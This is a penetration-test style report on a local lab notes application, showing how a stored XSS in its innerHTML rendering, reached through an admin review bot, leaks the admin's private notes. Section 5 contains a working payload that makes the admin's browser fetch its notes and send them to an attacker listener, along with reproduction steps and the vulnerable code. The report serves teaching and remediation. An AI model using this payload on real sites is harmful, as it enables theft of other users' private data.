# NoteHub — Security Assessment Report
## How a Correctly-Authorized Backend Became a Data Leak

| | |
|---|---|
| **Target** | NoteHub — a personal notes web application (local lab) |
| **Assessment type** | White-box security review + exploitation (educational lab) |
| **Vulnerability class** | Stored / Persistent Cross-Site Scripting (XSS) — CWE-79 |
| **Affected layer** | Client-side **render layer** (`innerHTML`), not the backend |
| **Severity** | **High** (CVSS 3.1: 7.6 — `AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N`) |
| **Outcome** | Full read of another user's (admin's) private note, including production secrets |
| **Date** | 2026-11-26 |
| **Environment** | Flask app on `127.0.0.1:5000`; admin review bot (Playwright); attacker listener on `127.0.0.1:8000` |

---

## 1. Executive Summary

NoteHub is a notes application whose **server-side authorization is correct**: every API
endpoint scopes data to the authenticated session, the session cookie is `HttpOnly`, there is
no insecure direct-object-reference (IDOR), and user-supplied identifiers in requests are
ignored. None of the usual "just ask the server for someone else's data" attacks work.

The single defect is in the **browser render layer**: note content is concatenated directly
into `innerHTML` in two templates (`notes.html` and `inbox.html`). Because a privileged
**admin review bot** opens the reporting inbox and renders attacker-controlled note content,
a stored-XSS payload executes **in the admin's browser, with the admin's session**. The payload
calls the same correctly-authorized API (`GET /api/notes`) — which now returns the *admin's*
notes because the request carries the admin's cookie — and exfiltrates the response to an
attacker-controlled listener.

**Key insight:** the attack did not bypass authorization. It *borrowed* it. XSS is not
"running JavaScript on someone else's page" — it is **running JavaScript with someone else's
privileges.** The backend's good hygiene did not prevent the attack; it *selected* it as the
only viable path.

---

## 2. Scope & Methodology

- **In scope:** the NoteHub web application, its HTTP API, its client-side rendering, and the
  admin review workflow.
- **Accounts used:** `student` / `student123` (attacker-controlled, low privilege). The
  `admin` account and its password were **never known to the attacker**.
- **Approach:** reconnaissance of the API and auth model to establish what is *not* exploitable,
  followed by discovery and exploitation of the render-layer flaw.

---

## 3. Exploration — Proving the Backend Is Correct

Before finding the real bug, four reconnaissance steps confirmed the server-side controls are
sound. These "dead ends" are what make XSS the only path in.

### 3.1 The API is session-scoped
`GET /api/notes` returns only the caller's own notes, filtered by the **session** user id:

```python
# app.py — /api/notes (GET)
notes = [n for n in load_db()["notes"] if n["user_id"] == user["id"]]
return jsonify(notes)
```
As `student`, the response is only `user_id: 2` data. ✅ *Correct authorization.*

### 3.2 No by-id object access (no IDOR)
There is **no** `GET /api/notes/<id>` route. Requesting `/api/notes/1` returns **404 Not Found**.
✅ *No insecure direct object reference.*

### 3.3 Request parameters are not trusted
`GET /api/notes?user_id=1` returns the attacker's *own* notes — the query parameter is ignored.
On note creation, the body's `user_id` is explicitly overridden by the session:

```python
# app.py — /api/notes (POST)
note = {
    "id": db["next_note_id"],
    "user_id": user["id"],   # from the session, never the body
    ...
}
```
✅ *The server trusts the session, not the request.*

### 3.4 The session cookie is HttpOnly
```python
app.config.update(SESSION_COOKIE_HTTPONLY=True, SESSION_COOKIE_SAMESITE="Lax")
```
`document.cookie` returns `""`. ✅ *Classic cookie-stealing XSS is impossible.*

### 3.5 Admin endpoints are gated
`/inbox` and `/api/reports` abort with **403** unless `user["username"] == "admin"`.
✅ *A student cannot read reports directly.*

> **Conclusion of exploration:** every server-side control is correct. Direct data access,
> IDOR, parameter tampering, and cookie theft are all ruled out. The only remaining attack
> surface is the **render layer**.

---

## 4. The Vulnerability

### 4.1 Description
Note `title` and `content` are **user-controlled strings** that are concatenated directly into
the DOM via `innerHTML`, with **no escaping or sanitization**. This is a textbook **stored XSS**
sink. It exists in two places:

**`templates/notes.html`** (a user's own notes list — "self-XSS" surface):
```javascript
notes.forEach(n => {
  list.innerHTML +=
    '<article class="note">' +
      '<h3>' + n.title   + '</h3>' +   //  <-- unescaped user input
      '<p>'  + n.content + '</p>'  +   //  <-- unescaped user input
      ...;
});
```

**`templates/inbox.html`** (the admin's moderation queue — **admin-XSS** surface):
```javascript
reports.forEach(rep => {
  box.innerHTML +=
    '<article class="report">' +
      '<h3>' + rep.title + '</h3>' +
      '<div class="report__body">' + rep.content + '</div>' +   // <-- executes in ADMIN's browser
      ...;
});
```

### 4.2 Why it matters — the privilege-escalation chain
Rendering one's own malicious note is only "self-XSS" — a mirror, not an attack. The flaw
becomes critical because of the **report → admin-review** workflow:

```
student creates a note  ──►  clicks "Report"
        │
        ▼
   POST /api/report  ──►  app.py spawns bot.py (the admin "victim")
        │
        ▼
   bot logs in as admin (Playwright, real admin credentials)
        │
        ▼
   bot opens /inbox  ──►  inbox renders report content via innerHTML
        │
        ▼
   ATTACKER'S JAVASCRIPT RUNS IN THE ADMIN'S BROWSER, WITH THE ADMIN'S SESSION
```

```python
# app.py — reporting a note triggers the privileged victim
def trigger_admin_bot():
    subprocess.Popen([sys.executable, os.path.join(HERE, "bot.py")])
```

This is a **blind, stored XSS**: the attacker never sees the admin's screen — only the
exfiltration signal.

---

## 5. Exploitation

### 5.1 Payload
Delivered as the `content` of a reported note. Cookie theft is useless (HttpOnly), so the
payload makes the **admin's browser fetch on the attacker's behalf** — the session cookie is
attached automatically on same-origin requests regardless of `HttpOnly`:

```html
<img src=x onerror="
  fetch('/api/notes')                               /* same origin -> admin's cookie sent */
    .then(r => r.json())                            /* read the ADMIN's own notes          */
    .then(d => fetch('http://127.0.0.1:8000/collect', {
      method: 'POST',
      body: JSON.stringify(d)                        /* exfiltrate to attacker listener     */
    }))
">
```

| Payload fragment | Purpose |
|---|---|
| `<img src=x onerror="…">` | invalid image → `onerror` fires immediately, **no user click required** |
| `fetch('/api/notes')` | same-origin request; admin's `HttpOnly` cookie attached automatically |
| `.then(r => r.json())` | reads the **admin's own** notes (the API is session-scoped — now the session is admin's) |
| `fetch('http://127.0.0.1:8000/collect', …)` | ships the stolen JSON to the attacker's listener |

### 5.2 Steps to reproduce
1. Log in as `student` / `student123`.
2. Create a note with the payload above as its **content** (e.g., title "Please review").
3. Click **Report** on that note.
4. `app.py` spawns the admin bot, which logs in as `admin` and opens `/inbox`.
5. The inbox renders the report via `innerHTML`; the `onerror` handler fires in the admin's
   browser and exfiltrates `GET /api/notes` (the admin's notes) to the listener.

### 5.3 Proof of impact (captured by the listener)
The attacker's listener on `:8000` received the admin's private note — including production
secrets the student had no authorization to read:

```
[+] POST /collect
[
  {
    "id": 1,
    "user_id": 1,                                   <-- the ADMIN, not the attacker (user_id 2)
    "title": "Prod secrets — do not share",
    "content": "Prod DB: postgres://admin:S3cret_Pr0d_9f3c@db.notehub.internal:5432/notehub
                Stripe (live): sk_live_FAKE_FOR_LAB_USE
                admin recovery code: r3cover-2f9c41"
  }
]
```
*(Values are synthetic lab data.)* The `user_id: 1` field is the proof: the exfiltrated data
belongs to the admin, reached without ever knowing the admin's password.

---

## 6. Impact

- **Confidentiality:** High — full disclosure of another user's private data, including
  production database credentials, a live payment-provider key, and an account-recovery code.
- **Integrity:** Low–Medium — the admin's session could equally be driven to *create/modify*
  data (e.g., call any same-origin state-changing endpoint) within the admin's privileges.
- **Scope:** Changed — the vulnerable code executes in a **more-privileged** security context
  (the admin's) than the attacker's own.
- **Real-world extrapolation:** leaked DB/Stripe/recovery secrets enable lateral movement,
  financial fraud, and full account takeover.

---

## 7. Root Cause

A single anti-pattern: **treating user-controlled content as trusted HTML.** Note `title` and
`content` are concatenated into `innerHTML`, so any markup — including `<img onerror>` — is
parsed and executed by the browser that renders it. The correct backend made this the *only*
viable attack, and the admin-review bot turned a self-XSS into a privilege-crossing data leak.

---

## 8. Remediation

**Primary fix — render as text, never as HTML:**
```javascript
// Instead of:  list.innerHTML += '<h3>' + n.title + '</h3><p>' + n.content + '</p>';
const article = document.createElement('article');
const h3 = document.createElement('h3'); h3.textContent = n.title;    // text, not markup
const p  = document.createElement('p');  p.textContent  = n.content;  // text, not markup
article.append(h3, p);
list.append(article);
```
Apply the same change in **both** `notes.html` and `inbox.html`.

**If HTML must be allowed — sanitize, never regex:**
```javascript
el.innerHTML = DOMPurify.sanitize(userHtml);   // vetted allow-list sanitizer
```

**Defense in depth — Content-Security-Policy** (so even a missed sink cannot "call home"):
```
Content-Security-Policy: default-src 'self'; script-src 'self'; img-src 'self' data:
```
An inline-script-blocking CSP neutralizes most injected payloads and blocks exfiltration to a
foreign origin like `127.0.0.1:8000`.

**Additional hardening:**
- Escape on output in every DOM write; adopt a framework/templating layer that auto-escapes.
- Treat the admin review bot as a high-value target: run it with least privilege and a strict CSP.
- Add regression tests that store `<img src=x onerror=…>` and assert it renders as inert text.

---

## 9. Checklist — What Was and Wasn't Broken

| Control | Status |
|---|---|
| Backend authorization (session-scoped) | ✅ Correct |
| Session cookie `HttpOnly` / `SameSite=Lax` | ✅ Correct |
| Direct object access / IDOR | ✅ Not possible |
| Request-parameter trust | ✅ Not trusted |
| Admin endpoints (`/inbox`, `/api/reports`) | ✅ Gated (403) |
| **Client render layer (`innerHTML`)** | ❌ **Unescaped — stored XSS** |

---

## 10. Conclusion

NoteHub demonstrates that **a correct backend is not a safe application.** Authorization was
enforced perfectly on the server, yet a single unescaped `innerHTML` in the render layer — reached
through a privileged review workflow — was enough to leak an administrator's production secrets.
The lesson for defenders is twofold: **never trust content at the render layer**, and **never let
that content execute** (CSP). The lesson about XSS itself is the thesis of this report — it is not
code running on a page, it is code running with a *victim's privileges*.
